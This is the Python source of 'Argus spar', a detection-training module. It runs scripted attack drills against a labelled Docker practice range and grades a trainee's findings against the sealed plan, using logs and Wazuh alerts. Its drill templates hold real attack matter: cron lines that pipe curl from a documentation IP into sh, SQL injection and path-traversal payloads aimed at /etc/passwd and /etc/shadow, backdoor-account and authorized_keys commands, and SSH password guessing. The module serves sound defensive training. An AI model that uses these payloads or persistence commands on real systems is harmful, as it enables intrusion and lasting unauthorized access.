"""Argus — spar: Argus attacks a practice box in secret, you hunt, it grades.

A round:
  1. start   picks a drill you are weak at, writes the full plan (what, when,
             names, payloads) and seals it: the SHA-256 of the plan is shown to
             you and kept in history. A background runner carries it out at a
             random moment inside the window, among harmless noise.
  2. you     hunt in Wazuh and the logs.
  3. answer  you say what happened, when, and one detail. Ordinary code scores
             it against the sealed plan, shows the log lines and the Wazuh
             findings you could have used, undoes the attack, and adjusts the
             difficulty.

The seal stops Argus from changing the answer after you reply. It cannot stop
you from reading spar/rounds/ early: that only cheats yourself.

Every drill is a fixed template that only touches the range container (label
argus.range=1). The AI never writes attacks; it can only add coaching.
"""
import base64
import hashlib
import json
import os
import random
import re
import secrets
import shutil
import signal
import subprocess
import sys
import time
import urllib.error
import urllib.request
from datetime import datetime, timedelta
from pathlib import Path

import arguslib.state as S

RANGE = "argus-range"            # container and network name
LABEL = "argus.range"            # docker label every range object carries
SPAR_DIR = S.ROOT / "spar"
BAIT_IP = "203.0.113.7"          # TEST-NET-3: documentation only, never routable
WORDS = ["123456", "password", "deploy2024", "Summer2026!", "qwerty", "letmein",
         "admin123", "welcome1", "changeme", "P@ssw0rd", "dragon", "monkey",
         "iloveyou", "trustno1", "football", "master"]


class SparError(Exception):
    pass


# ── the menu you answer from ─────────────────────────────────────────────
MENU = [
    ("ssh-guess", "SSH password guessing"),
    ("new-user", "New user account created (backdoor account)"),
    ("cron", "Scheduled task added (cron persistence)"),
    ("ssh-key", "SSH key added (key backdoor)"),
    ("web", "Web attack (SQL injection or path traversal)"),
    ("exfil", "Data copied out of the box (exfiltration)"),
    ("logwipe", "Logs deleted or edited (log tampering)"),
    ("none", "Nothing malicious happened"),
]
DRILLS = ("ssh-guess", "new-user", "cron", "ssh-key", "web")   # what can really run
TITLE = dict(MENU)


# ── drills: fixed templates; every name is drawn from a fixed list ───────
def _pubkey(rng, comment) -> str:
    """A well-formed ed25519 public key whose private half never existed."""
    blob = b"".join(len(x).to_bytes(4, "big") + x
                    for x in (b"ssh-ed25519", rng.randbytes(32)))
    return f"ssh-ed25519 {base64.b64encode(blob).decode()} {comment}"


def _ssh(user, count, gap):
    return [{"kind": "ssh", "user": user, "gap": gap} for _ in range(count)]


def drill_ssh_guess(level, rng):
    if level == 1:
        users = ["root", "admin", "test", "oracle", "ubuntu"]
        steps = [{"kind": "ssh", "user": users[i % 5], "gap": 0.3} for i in range(15)]
    elif level == 2:
        steps = _ssh("deploy", 8, 1.0)
    else:   # below the usual "8 failures in 2 minutes" brute-force threshold
        steps = _ssh("deploy", 4, 45.0)
    for s in steps:
        s["password"] = rng.choice(WORDS)
    return {"steps": steps, "details": ["{gateway}"] + sorted({s["user"] for s in steps}),
            "evidence": {"file": "/var/log/auth.log", "grep": "Failed password"},
            "cleanup": []}


def drill_new_user(level, rng):
    name = rng.choice({1: ["hacker", "h4x0r"], 2: ["backupsvc", "svc-backup", "jenkins"],
                       3: ["systemd-net", "sysadm", "dbus-helper"]}[level])
    # Never touch an account that already exists: its cleanup would delete it.
    cmd = f"! id {name} >/dev/null 2>&1 && useradd -m -s /bin/bash {name}"
    if level >= 2:
        cmd += f" && usermod -aG sudo {name}"
    return {"steps": [{"kind": "exec", "cmd": cmd}], "details": [name],
            "evidence": {"file": "/var/log/auth.log", "grep": f"new user: name={name},"},
            "cleanup": [f"userdel -r {name} 2>/dev/null || true"]}


def drill_cron(level, rng):
    if level == 1:
        path, line = "/etc/cron.d/backdoor", f"* * * * * root curl -s http://{BAIT_IP}/x.sh | sh"
    elif level == 2:
        path = "/etc/cron.d/logrotate-check"
        line = f"*/5 * * * * root /usr/bin/curl -fs http://{BAIT_IP}/u -o /tmp/.u && sh /tmp/.u"
    else:
        path = "/var/spool/cron/crontabs/deploy"
        line = f"@reboot /bin/sh -c 'curl -fs http://{BAIT_IP}/s | sh'"
    if level < 3:
        cmd = f"[ ! -e {path} ] && printf '%s\\n' \"{line}\" > {path} && chmod 644 {path}"
        undo = f"rm -f {path}"
    else:
        cmd = (f"! crontab -l -u deploy >/dev/null 2>&1 && "
               f"(echo '15 3 * * * /usr/bin/find /tmp -mtime +7 -delete'; echo \"{line}\")"
               f" | crontab -u deploy -")
        undo = "crontab -r -u deploy 2>/dev/null || true"
    return {"steps": [{"kind": "exec", "cmd": cmd}],
            "details": [path, Path(path).name, BAIT_IP],
            "evidence": {"file": path, "grep": BAIT_IP}, "cleanup": [undo]}


def drill_ssh_key(level, rng):
    comment, path = {1: ("attacker@kali", "/root/.ssh/authorized_keys"),
                     2: ("deploy@ci-runner", "/root/.ssh/authorized_keys"),
                     3: ("deploy@laptop2", "/home/deploy/.ssh/authorized_keys")}[level]
    key = _pubkey(rng, comment)
    blob = key.split()[1]
    return {"steps": [{"kind": "exec", "cmd": f"echo '{key}' >> {path}"}],
            "details": [path, comment, blob[-16:]],
            "evidence": {"file": path, "grep": blob[-16:]},
            "cleanup": [f"sed -i '\\#{blob}#d' {path}"]}


SQLI = ["/login?user=admin'%20OR%201=1--&pass=x", "/login?user=1'%20UNION%20SELECT%20null,version()--&pass=x",
        "/search?q=1%27%20AND%20SLEEP(5)--", "/item?id=1;DROP%20TABLE%20users--"]
TRAVERSAL = ["/download?file=../../../../etc/passwd", "/static/..%2f..%2f..%2fetc%2fshadow",
             "/page?name=....//....//etc/hosts"]
UA_BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0"


def drill_web(level, rng):
    if level == 1:
        paths, ua = (SQLI * 4)[:15], "sqlmap/1.8.4#stable (https://sqlmap.org)"
    elif level == 2:
        paths, ua = SQLI[:4] + TRAVERSAL + SQLI[:1], UA_BROWSER
    else:
        paths, ua = [rng.choice(SQLI), rng.choice(TRAVERSAL), rng.choice(SQLI)], UA_BROWSER
    gap = {1: 0.2, 2: 1.5, 3: 20.0}[level]
    steps = [{"kind": "http", "path": p, "ua": ua, "gap": gap} for p in paths]
    details = ["{gateway}", "sqlmap"] if level == 1 else ["{gateway}"]
    details += sorted({re.split(r"[?;]", p)[0] for p in paths} - {"/static/..%2f..%2f..%2fetc%2fshadow"})
    return {"steps": steps, "details": details,
            "evidence": {"file": "/var/log/nginx/access.log", "grep": paths[0]},
            "cleanup": []}


def drill_none(level, rng):
    return {"steps": [], "details": [], "evidence": {}, "cleanup": []}


DRILL_FN = {"ssh-guess": drill_ssh_guess, "new-user": drill_new_user,
            "cron": drill_cron, "ssh-key": drill_ssh_key, "web": drill_web,
            "none": drill_none}

BENIGN = ["/", "/", "/login?user=alice&pass=hunter22", "/favicon.ico", "/robots.txt",
          "/docs/deploy-runbook", "/oncall"]


def noise(level, rng, window, drill):
    """Harmless background activity, so the attack is not the only thing in
    the logs. A quiet round also gets one ordinary mistyped login."""
    n = {1: 0, 2: 8, 3: 25}[level] if drill != "none" else 12
    out = [{"kind": "http", "path": rng.choice(BENIGN), "ua": UA_BROWSER,
            "at": rng.uniform(5, window), "noise": True} for _ in range(n)]
    if drill == "none" or level == 3:
        out.append({"kind": "ssh", "user": "deploy", "password": "deploy2025",
                    "at": rng.uniform(5, window), "noise": True})
    return out


# ── files and history ────────────────────────────────────────────────────
def rounds_dir() -> Path:
    return SPAR_DIR / "rounds"


def history() -> list:
    p = SPAR_DIR / "history.jsonl"
    if not p.exists():
        return []
    return [json.loads(l) for l in p.read_text().splitlines() if l.strip()]


def _append_history(rec: dict) -> None:
    SPAR_DIR.mkdir(parents=True, exist_ok=True)
    with (SPAR_DIR / "history.jsonl").open("a") as fh:
        fh.write(json.dumps(rec) + "\n")


def _private_write(path: Path, data: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w") as fh:
        fh.write(data)


def seal_of(plan: dict) -> str:
    return hashlib.sha256(json.dumps(plan, sort_keys=True).encode()).hexdigest()


def load_plan(rid: str) -> dict:
    """The sealed plan, after checking it still matches its seal."""
    if not re.fullmatch(r"\d{8}-\d{6}-[0-9a-f]{4}", rid):
        raise SparError(f"bad round id {rid}")
    started = next((h for h in history() if h.get("id") == rid and h["event"] == "start"), None)
    if started is None:
        raise SparError(f"no round {rid} in history")
    try:
        plan = json.loads((rounds_dir() / f"{rid}.json").read_text())
    except (OSError, ValueError) as e:
        raise SparError(f"sealed plan for {rid} is unreadable: {e}")
    if seal_of(plan) != started["seal"]:
        raise SparError(f"SEAL BROKEN for round {rid}: the plan was changed after it was sealed")
    return plan


def current_round():
    """The newest round that has not been answered yet, or None."""
    hs = history()
    done = {h["id"] for h in hs if h["event"] in ("graded", "cancelled")}
    open_ = [h for h in hs if h["event"] == "start" and h["id"] not in done]
    return open_[-1] if open_ else None


# ── choosing what to throw at you ────────────────────────────────────────
def skill_table(hs=None) -> dict:
    """{drill: {"level": n, "scores": [...]}} from graded rounds."""
    table = {d: {"level": 1, "scores": []} for d in DRILLS + ("none",)}
    for h in (hs if hs is not None else history()):
        if h["event"] == "graded":
            t = table.setdefault(h["drill"], {"level": 1, "scores": []})
            t["scores"].append(h["score"])
            t["level"] = h["next_level"]
    return table


def next_level(level, recent) -> int:
    """Two strong rounds in a row: harder. A bad one: easier."""
    if len(recent) >= 2 and min(recent[-2:]) >= 80:
        return min(3, level + 1)
    if recent and recent[-1] <= 40:
        return max(1, level - 1)
    return level


def choose(rng, hs=None) -> tuple:
    """Pick the next drill: every drill once first, never the same one twice
    in a row, then weak spots more often."""
    hs = history() if hs is None else hs
    table = skill_table(hs)
    graded = [h["drill"] for h in hs if h["event"] == "graded"]
    if len(graded) >= 3 and rng.random() < 0.1:
        return "none", 1
    last = next((d for d in reversed(graded) if d in DRILLS), None)
    pool = [d for d in DRILLS if d != last] or list(DRILLS)
    untried = [d for d in pool if not table[d]["scores"]]
    if untried:
        d = rng.choice(untried)
        return d, table[d]["level"]
    weights = []
    for d in pool:
        sc = table[d]["scores"][-3:]
        weights.append(1.0 + (100 - sum(sc) / len(sc)) / 25)
    d = rng.choices(pool, weights)[0]
    return d, table[d]["level"]


# ── docker plumbing (only ever against the labelled range) ───────────────
def docker(*args, input=None, timeout=60) -> subprocess.CompletedProcess:
    if not shutil.which("docker"):
        raise SparError("docker is not installed")
    return subprocess.run(["docker", *args], capture_output=True, text=True,
                          input=input, timeout=timeout)


def range_info() -> dict:
    """Name, IP and gateway of the range, refusing anything not labelled."""
    p = docker("inspect", RANGE)
    if p.returncode:
        raise SparError("no practice range yet: run `argus spar setup` first")
    c = json.loads(p.stdout)[0]
    if (c["Config"].get("Labels") or {}).get(LABEL) != "1":
        raise SparError(f"container {RANGE} is not labelled {LABEL}=1, refusing to touch it")
    if not c["State"].get("Running"):
        raise SparError(f"{RANGE} is not running: docker start {RANGE}")
    net = (c["NetworkSettings"]["Networks"] or {}).get(RANGE)
    if not net or not net.get("IPAddress"):
        raise SparError(f"{RANGE} is not on the {RANGE} network")
    return {"ip": net["IPAddress"], "gateway": net["Gateway"]}


def range_exec(cmd: str, timeout=30) -> str:
    range_info()
    p = docker("exec", RANGE, "sh", "-c", cmd, timeout=timeout)
    if p.returncode:
        raise SparError(f"range command failed ({p.returncode}): {p.stderr.strip()[:200]}")
    return p.stdout


ASKPASS = '#!/bin/sh\nprintf "%s\\n" "$ARGUS_PW"\n'


def ssh_attempt(ip, user, password) -> None:
    """One failed password login, exactly as a guessing tool would make it."""
    ap = SPAR_DIR / "askpass.sh"
    if not ap.exists():
        _private_write(ap, ASKPASS)
        ap.chmod(0o700)
    env = dict(os.environ, SSH_ASKPASS=str(ap), SSH_ASKPASS_REQUIRE="force",
               DISPLAY=os.environ.get("DISPLAY", ":0"), ARGUS_PW=password)
    subprocess.run(["ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
                    "-o", "PreferredAuthentications=password", "-o", "PubkeyAuthentication=no",
                    "-o", "NumberOfPasswordPrompts=1", "-o", "ConnectTimeout=5",
                    "-o", "LogLevel=ERROR", f"{user}@{ip}", "true"],
                   stdin=subprocess.DEVNULL, capture_output=True, env=env, timeout=20,
                   start_new_session=True)


def http_get(ip, path, ua) -> int:
    req = urllib.request.Request(f"http://{ip}{path}", headers={"User-Agent": ua})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except (urllib.error.URLError, OSError):
        return 0


def run_step(step, ip) -> str:
    k = step["kind"]
    if k == "ssh":
        ssh_attempt(ip, step["user"], step["password"])
        return f"ssh {step['user']}"
    if k == "http":
        return f"http {http_get(ip, step['path'], step['ua'])} {step['path']}"
    if k == "exec":
        range_exec(step["cmd"])
        return "exec"
    raise SparError(f"unknown step kind {k}")


# ── a round ──────────────────────────────────────────────────────────────
def build_plan(drill, level, window, rng, now=None, immediate=False) -> dict:
    """immediate: attack a few seconds from now (for testing the range)."""
    now = now or time.time()
    if drill not in DRILL_FN or level not in (1, 2, 3):
        raise SparError(f"unknown drill {drill} or level {level}")
    body = DRILL_FN[drill](level, rng)
    attack_len = sum(s.get("gap", 0) for s in body["steps"])
    if immediate:
        window = attack_len + 40
    latest = max(30.0, window - attack_len - 30)
    at = 3.0 if immediate else rng.uniform(min(30.0, latest), latest)
    timeline = []
    t = at
    for s in body["steps"]:
        timeline.append({**s, "at": round(t, 2)})
        t += s.get("gap", 0)
    timeline += noise(level, rng, window, drill)
    timeline.sort(key=lambda s: s["at"])
    return {"drill": drill, "level": level, "created": now, "window": window,
            "steps": timeline, "details": body["details"], "evidence": body["evidence"],
            "cleanup": body["cleanup"], "nonce": secrets.token_hex(16)}


def start(window=1800, drill=None, level=None, rng=None, spawn=True, immediate=False) -> dict:
    if current_round():
        raise SparError("a round is already open: answer it with `argus spar answer`")
    range_info()
    rng = rng or random.Random(secrets.randbits(64))
    if drill is None:
        drill, auto = choose(rng)
        level = level or auto
    if drill not in DRILL_FN:
        raise SparError(f"unknown drill {drill}: one of {', '.join(DRILL_FN)}")
    plan = build_plan(drill, int(level or skill_table()[drill]["level"]), window, rng,
                      immediate=immediate)
    rid = (datetime.fromtimestamp(plan["created"]).strftime("%Y%m%d-%H%M%S")
           + "-" + secrets.token_hex(2))
    _private_write(rounds_dir() / f"{rid}.json", json.dumps(plan, sort_keys=True, indent=1))
    rec = {"event": "start", "id": rid, "seal": seal_of(plan), "ts": plan["created"],
           "window": plan["window"]}
    _append_history(rec)
    if spawn:
        log = (rounds_dir() / f"{rid}.runner.log").open("w")
        p = subprocess.Popen([sys.executable, str(S.ROOT / "argus.py"), "spar", "_run", rid],
                             stdout=log, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL,
                             start_new_session=True)
        _private_write(rounds_dir() / f"{rid}.pid", str(p.pid))
    return rec


def run_round(rid, sleep=time.sleep, clock=time.time) -> None:
    """Background runner: carry out the sealed plan, logging what really ran."""
    plan = load_plan(rid)                          # refuses a tampered plan
    ip = range_info()["ip"]
    runlog = rounds_dir() / f"{rid}.run.jsonl"
    for step in plan["steps"]:
        wait = plan["created"] + step["at"] - clock()
        if wait > 0:
            sleep(wait)
        t0 = clock()
        try:
            out = run_step(step, ip)
        except Exception as e:                     # log it, keep the round going
            out = f"error: {e}"
        with runlog.open("a") as fh:
            fh.write(json.dumps({"t": t0, "noise": bool(step.get("noise")),
                                 "kind": step["kind"], "out": out}) + "\n")


def runlog(rid) -> list:
    p = rounds_dir() / f"{rid}.run.jsonl"
    return [json.loads(l) for l in p.read_text().splitlines()] if p.exists() else []


def stop_runner(rid) -> None:
    """Stop this round's runner, and only it: a stale pid may belong to
    something else by now, so check its command line first."""
    p = rounds_dir() / f"{rid}.pid"
    try:
        pid = int(p.read_text())
        cmd = Path(f"/proc/{pid}/cmdline").read_bytes().split(b"\0")
        if b"_run" in cmd and rid.encode() in cmd:
            os.killpg(pid, signal.SIGTERM)
    except (OSError, ValueError):
        pass


# ── grading ──────────────────────────────────────────────────────────────
def parse_when(text, ref: float):
    """'14:52', '2:52pm', '14:52:10' -> epoch seconds on the day nearest ref."""
    m = re.fullmatch(r"\s*(\d{1,2}):(\d{2})(?::(\d{2}))?\s*([ap]m)?\s*", text or "", re.I)
    if not m:
        return None
    h, mi, se = int(m[1]), int(m[2]), int(m[3] or 0)
    if m[4]:
        h = h % 12 + (12 if m[4].lower() == "pm" else 0)
    if h > 23 or mi > 59 or se > 59:
        return None
    base = datetime.fromtimestamp(ref)
    cands = [(base.replace(hour=h, minute=mi, second=se, microsecond=0)
              + timedelta(days=d)).timestamp() for d in (-1, 0, 1)]
    return min(cands, key=lambda c: abs(c - ref))


def _norm(s) -> str:
    return re.sub(r"\s+", " ", str(s)).strip().lower()


def grade(plan, ran, what, when, detail, answered_at, gateway) -> dict:
    """Score against the sealed plan. 50 for what, 20 for when, 30 for detail."""
    attack = [r for r in ran if not r["noise"]]
    attack_t = attack[0]["t"] if attack else None
    truth = plan["drill"]
    res = {"truth": truth, "what": what, "what_ok": what == truth, "points": {}}
    res["points"]["what"] = 50 if res["what_ok"] else 0
    if truth == "none" or not plan["steps"] or not any(not s.get("noise") for s in plan["steps"]):
        res["points"]["when"] = 20 if res["what_ok"] else 0
        res["points"]["detail"] = 30 if res["what_ok"] else 0
        res["attack_t"] = None
    else:
        res["attack_t"] = attack_t
        t = parse_when(when, attack_t or plan["created"])
        res["when_t"] = t
        off = abs(t - attack_t) if (t and attack_t) else None
        res["when_off"] = off
        res["points"]["when"] = 20 if off is not None and off <= 180 else (
            10 if off is not None and off <= 600 else 0)
        if not res["what_ok"]:          # right clue, wrong story: half credit
            res["points"]["when"] //= 2
        d = _norm(detail)
        details = [x.replace("{gateway}", gateway) for x in plan["details"]]
        hit = next((x for x in details if len(x) >= 3 and _norm(x) in d), None)
        res["detail_hit"] = hit
        res["points"]["detail"] = (30 if res["what_ok"] else 15) if hit else 0
        res["details"] = details
    res["score"] = sum(res["points"].values())
    res["ttd"] = (answered_at - attack_t) if attack_t else None
    res["early"] = any(not s.get("noise") for s in plan["steps"]) and not attack
    return res


def evidence_lines(plan, ran, limit=3) -> list:
    """The real log lines on the range that gave the attack away."""
    ev = plan.get("evidence") or {}
    if not ev or not any(not r["noise"] for r in ran):
        return []
    try:
        out = range_exec(f"grep -F -- {_q(ev['grep'])} {_q(ev['file'])} 2>/dev/null | tail -n {limit}")
    except SparError:
        return []
    return [l for l in out.splitlines() if l.strip()]


def _q(s) -> str:
    return "'" + str(s).replace("'", "'\"'\"'") + "'"


# ── Wazuh: what did the SIEM actually raise? ─────────────────────────────
def wazuh_cfg() -> dict:
    return S.get_config_file().get("spar", {}) or {}


def _env_value(path, key):
    for line in Path(path).expanduser().read_text().splitlines():
        if line.startswith(key + "="):
            return line.split("=", 1)[1]
    return None


WAZUH_SETTLE = 150  # measured on Wazuh 5.0: file alerts ~36 s, login and account alerts ~96 s


def _event_time(src) -> float:
    """When the event happened (not when Wazuh indexed it)."""
    ev = src.get("event") or {}
    stamp = ev.get("start")
    if not stamp and str(ev.get("original", "")).startswith("{"):
        try:
            stamp = json.loads(ev["original"])["data"]["event"]["created"]
        except (ValueError, KeyError, TypeError):
            stamp = None
    stamp = stamp or src.get("@timestamp", "")
    m = re.match(r"(\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d)(\.\d+)?(Z|[+-]\d\d:?\d\d)?", stamp)
    if not m:
        return 0.0
    frac = (m[2] or ".0")[:7]
    tz = "+00:00" if m[3] in (None, "Z") else m[3]
    return datetime.fromisoformat(m[1] + frac + tz).timestamp()


def wazuh_findings(t0, t1, cfg=None) -> list:
    """Findings Wazuh 5 raised for the range between t0 and t1. The password is
    read from your Wazuh credentials file and sent on stdin, never in argv."""
    cfg = cfg if cfg is not None else wazuh_cfg()
    c = cfg.get("wazuh_indexer_container")
    if not c:
        return None
    pw = _env_value(cfg.get("wazuh_credentials", ""), cfg.get("wazuh_password_key",
                                                           "WAZUH_INDEXER_ADMIN_PASSWORD"))
    if not pw:
        raise SparError("Wazuh password not found in wazuh_credentials")
    user = cfg.get("wazuh_user", "admin")
    iso = lambda t: datetime.fromtimestamp(t).astimezone().isoformat()
    body = json.dumps({"size": 200, "sort": [{"@timestamp": "asc"}], "query": {"bool": {"filter": [
        {"term": {"wazuh.agent.name": RANGE}},
        {"range": {"@timestamp": {"gte": iso(t0), "lte": iso(t1 + WAZUH_SETTLE)}}}]}}})
    url = "https://localhost:9200/wazuh-findings-v5-*/_search"
    p = docker("exec", "-i", c, "curl", "-sk", "-K", "-", "-H", "Content-Type: application/json",
               "-d", body, url, input=f'user = "{user}:{pw}"\n', timeout=30)
    try:
        hits = json.loads(p.stdout)["hits"]["hits"]
    except (ValueError, KeyError):
        raise SparError(f"Wazuh query failed: {(p.stdout or p.stderr)[:200]}")
    out = []
    for h in hits:
        s = h["_source"]
        r = (s.get("wazuh") or {}).get("rule") or {}
        et = _event_time(s)
        if et and et < t0:          # indexed late, but it happened before the window
            continue
        out.append({"title": r.get("title", "?"), "level": r.get("level", "?"),
                    "ts": s.get("@timestamp", ""), "t": et,
                    "line": (s.get("event") or {}).get("original", "")})
    return out


def summarize_findings(found) -> list:
    counts = {}
    for f in found:
        k = (f["level"], re.sub(r" - \S+$", "", f["title"]))
        counts[k] = counts.get(k, 0) + 1
    order = {"critical": 0, "high": 1, "medium": 2, "low": 3}
    return sorted(((n, lvl, title) for (lvl, title), n in counts.items()),
                  key=lambda x: (order.get(x[1], 9), -x[0]))


# ── answer: the reveal ───────────────────────────────────────────────────
def answer(what, when, detail, now=None, sleep=time.sleep, on_wait=None) -> dict:
    cur = current_round()
    if cur is None:
        raise SparError("no open round: start one with `argus spar start`")
    rid = cur["id"]
    now = now or time.time()
    plan = load_plan(rid)
    stop_runner(rid)
    ran = runlog(rid)
    broken = [r["out"] for r in ran if not r["noise"] and r["out"].startswith("error")]
    if broken:     # the drill itself failed: no score, and nothing of ours to undo
        _append_history({"event": "cancelled", "id": rid, "ts": now, "reason": broken[0]})
        return {"id": rid, "void": broken[0]}
    gw = range_info()["gateway"]
    res = grade(plan, ran, what, when, detail, now, gw)
    res["id"], res["seal"], res["level"] = rid, cur["seal"], plan["level"]
    res["evidence_lines"] = evidence_lines(plan, ran)
    attack = [r for r in ran if not r["noise"]]
    t0, t1 = ((attack[0]["t"] - 5, attack[-1]["t"] + 120) if attack
              else (plan["created"], now))      # a quiet round: what did the noise trip?
    prev = [h["ts"] for h in history() if h["event"] in ("graded", "cancelled")]
    if prev:                                    # the last round's cleanup is not news
        t0 = max(t0, prev[-1] + 1)
    try:
        # Never call it a gap just because Wazuh has not caught up yet.
        last = (attack or ran or [{"t": plan["created"]}])[-1]["t"]
        wait = last + WAZUH_SETTLE - time.time()
        if wait > 0 and wazuh_cfg().get("wazuh_indexer_container"):
            if on_wait:
                on_wait(wait)
            sleep(wait)
        res["wazuh"] = wazuh_findings(t0, t1)
    except SparError as e:
        res["wazuh"], res["wazuh_error"] = None, str(e)
    res["cleaned"] = []
    for cmd in plan["cleanup"]:
        try:
            range_exec(cmd)
            res["cleaned"].append(cmd)
        except SparError as e:
            res.setdefault("cleanup_errors", []).append(str(e))
    hs = history()
    t = skill_table(hs).get(plan["drill"], {"level": 1, "scores": []})
    res["next_level"] = next_level(plan["level"], t["scores"] + [res["score"]])
    _append_history({"event": "graded", "id": rid, "drill": plan["drill"],
                     "level": plan["level"], "score": res["score"], "what_ok": res["what_ok"],
                     "ttd": res["ttd"], "next_level": res["next_level"], "ts": now,
                     "wazuh_alerts": (len(res["wazuh"]) if res.get("wazuh") is not None else None)})
    return res


def cancel() -> str:
    cur = current_round()
    if cur is None:
        raise SparError("no open round")
    stop_runner(cur["id"])
    plan = load_plan(cur["id"])
    for cmd in plan["cleanup"]:
        try:
            range_exec(cmd)
        except SparError:
            pass
    _append_history({"event": "cancelled", "id": cur["id"], "ts": time.time()})
    return cur["id"]


def stats(hs=None) -> dict:
    hs = hs if hs is not None else history()
    g = [h for h in hs if h["event"] == "graded"]
    out = {"rounds": len(g), "avg": round(sum(h["score"] for h in g) / len(g)) if g else None,
           "caught": sum(h["what_ok"] for h in g), "last": [h["score"] for h in g[-10:]],
           "by_drill": {}}
    ttd = sorted(h["ttd"] for h in g if h.get("ttd") and h["what_ok"])
    out["median_ttd"] = ttd[len(ttd) // 2] if ttd else None
    table = skill_table(hs)
    for d, t in table.items():
        if t["scores"]:
            out["by_drill"][d] = {"rounds": len(t["scores"]), "level": t["level"],
                                  "avg": round(sum(t["scores"]) / len(t["scores"]))}
    out["gaps"] = sorted({h["drill"] for h in g if h.get("wazuh_alerts") == 0})
    return out


# ── setup: build and start the range ─────────────────────────────────────
def setup(agent_deb=None, token=None, image="argus-range:latest") -> list:
    """Build the range image and (re)start the container. The Wazuh identity
    lives in the argus-range-ossec volume, so a token is needed only once."""
    log = []
    if docker("network", "inspect", RANGE).returncode:
        docker("network", "create", "--label", f"{LABEL}=1", RANGE)
        log.append(f"created network {RANGE}")
    if agent_deb:
        ctx = SPAR_DIR / "build"
        shutil.rmtree(ctx, ignore_errors=True)
        shutil.copytree(S.ROOT / "range", ctx)
        shutil.copy(Path(agent_deb).expanduser(), ctx / "wazuh-agent.deb")
        p = docker("build", "-q", "-t", image, str(ctx), timeout=900)
        shutil.rmtree(ctx, ignore_errors=True)
        if p.returncode:
            raise SparError(f"image build failed: {p.stderr.strip()[-400:]}")
        log.append(f"built {image}")
    elif docker("image", "inspect", image).returncode:
        raise SparError("no range image yet: pass --agent-deb with the Wazuh agent .deb "
                        "matching your manager")
    known = docker("volume", "inspect", f"{RANGE}-ossec").returncode == 0
    if not known and not token:
        raise SparError("first setup needs --token: a Wazuh enrollment token for address "
                        "wazuh.manager (see README, Sparring)")
    docker("rm", "-f", RANGE)
    args = ["run", "-d", "--name", RANGE, "--hostname", RANGE, "--label", f"{LABEL}=1",
            "--network", RANGE, "--add-host", "wazuh.manager:host-gateway",
            "-v", f"{RANGE}-ossec:/var/ossec/etc", "--restart", "unless-stopped",
            "--memory", "512m"]
    env = dict(os.environ)
    if token and not known:
        args += ["-e", "WAZUH_ENROLLMENT_TOKEN"]     # value from env, not argv
        env["WAZUH_ENROLLMENT_TOKEN"] = token
    p = subprocess.run(["docker", *args, image], capture_output=True, text=True, env=env)
    if p.returncode:
        raise SparError(f"could not start the range: {p.stderr.strip()[:300]}")
    log.append(f"started {RANGE} (" + ("existing Wazuh identity" if known else "enrolling") + ")")
    return log
